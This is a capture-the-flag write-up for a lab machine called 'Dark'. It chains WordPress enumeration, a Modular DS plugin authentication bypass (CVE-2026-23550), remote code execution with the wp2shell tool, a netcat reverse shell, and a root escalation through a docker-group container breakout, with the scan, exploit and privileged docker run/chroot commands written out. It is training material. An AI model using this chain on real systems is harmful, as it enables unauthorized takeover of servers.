# Dark


*Lab link: https://www.hacksmarter.org/courses/bb164cba-ddc9-4cb0-8e95-ad4853d0143c/


### Port Enumeration

rustscan:
```bash
rustscan -a 10.1.110.54 -g -- -Pn                            
10.1.110.54 -> [22,80]
```

nmap:
```bash
sudo nmap -sTCV -Pn -open -T4 10.1.110.54 -p 20,80            
[sudo] password for kali: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-22 22:02 -0400
Nmap scan report for 10.1.110.54
Host is up (0.027s latency).
Not shown: 1 closed tcp port (conn-refused)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-generator: WordPress 6.0
| http-robots.txt: 1 disallowed entry 
|_/wp-admin/
|_http-title: Dark &#8211; Just another WordPress site
```

### HTTP service enumeration
Enumerating web service using "feroxbuster". We can notice "WordPress" paths.
```bash
feroxbuster --url http://10.1.110.54 -w ~/tools/wordlist/big2_ah9bf3.txt -C 404
```

So I switched to scanning the CMS using "wpscan".
```bash
wpscan --url http://10.1.110.54 --enumerate p --plugins-detection aggressive --random-user-agent --api-token <my_token>
```

Giving that we don't have valid creds, and I did try some default password on "wp-login" pages without success, the most promising vulnerability is "CVE-2026-23550" in "Modular DS" plugin that could give us unauthenticated access. 
![[Pasted image 20260823120227.png]]

After trying to many exploits and not getting real result. I found the following blog indicating a simple request to a path will get a connected session:
https://hurayraiit.com/blog/cve-2026-23550-critical-privilege-escalation-in-wordpress-modular-ds-plugin-cvss-10/
![[Pasted image 20260823120116.png]]

And as soon I copy paste the path, I am logged in as "streetcoderadmin".
![[Pasted image 20260823120430.png]]

### RCE

We could upload a plugin or editing themes PHP files to get a web shell but instead, I used "wp2shell" exploit with "shell option". This will require to put the valid credentials is the command line so it will be able to push the RCE plugin.
![[Pasted image 20260823122026.png]]

So lets start by changing "streetcoderadmin" password to use it later.

![[Pasted image 20260823121506.png]]

Then, execute "wp2shell" exploit.
```bash
python3 wp2shell.py shell http://10.1.113.163 --user streetcoderadmin --password 'OW31jx5OivkcdV#TTQpp2I26' --interactive
```

It work! we are connected to the machine as "www-data" user.
![[Pasted image 20260823121706.png]]

![[Pasted image 20260823121729.png]]

### Privilege Escalation

"wp2shell" exploit Shell wasn't very responsive so I launched a listener on my machine and "netcat" to it from "wp2shell" shell session.
![[Pasted image 20260823123244.png]]
![[Pasted image 20260823123305.png]]

the "id" command gave a good hint to PE the machine through container breakout scenario, since we see that our user is member of "docker" group which give us "docker" execution as "root".

So first, we run a privileged container and mount the host root directory on it.
```bash
docker run -it --rm --privileged -v /:/mnt/host ubuntu:latest
```
![[Pasted image 20260823163947.png]]

Then, we change the current process directory using "chroot" which indirectly give us access to the machine root directory.
```bash
chroot /mnt/host /bin/bash
```
![[Pasted image 20260823165000.png]]

We can now see the root flag. That prove that we can access anything on this machine which can give many ways to compromise the machine more.
![[Pasted image 20260823165213.png]]


Happy Hunting!

---
References:
https://hurayraiit.com/blog/cve-2026-23550-critical-privilege-escalation-in-wordpress-modular-ds-plugin-cvss-10/
https://github.com/0xsha/wp2shell
https://infosecwriteups.com/privilege-escalation-using-docker-container-e9110713936b